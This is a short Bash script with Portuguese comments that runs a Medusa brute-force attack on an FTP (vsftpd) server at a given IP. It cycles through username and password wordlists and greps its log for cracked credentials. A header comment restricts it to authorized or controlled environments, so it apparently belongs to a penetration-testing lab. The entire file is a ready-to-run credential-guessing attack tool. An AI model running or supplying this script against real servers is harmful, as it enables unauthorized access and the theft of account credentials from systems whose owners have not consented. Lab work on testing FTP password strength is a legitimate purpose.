#!/usr/bin/env bash
#
# ataque_ftp.sh - Força bruta em FTP (vsftpd) com Medusa.
# USO EXCLUSIVO EM AMBIENTE AUTORIZADO / CONTROLADO.
#
# Uso: ./ataque_ftp.sh <IP_ALVO>
set -euo pipefail

ALVO="${1:-10.0.0.20}"
BASE="$(cd "$(dirname "$0")/.." && pwd)"
mkdir -p "$BASE/logs"

echo "[*] Iniciando força bruta FTP contra $ALVO..."
medusa -h "$ALVO" \
       -U "$BASE/wordlists/users.txt" \
       -P "$BASE/wordlists/passwords.txt" \
       -M ftp \
       -t 4 -f \
       -O "$BASE/logs/ftp_resultado.log"

echo "[+] Concluído. Procure por [SUCCESS] em logs/ftp_resultado.log"
grep -i "SUCCESS" "$BASE/logs/ftp_resultado.log" || echo "    Nenhuma credencial válida encontrada."
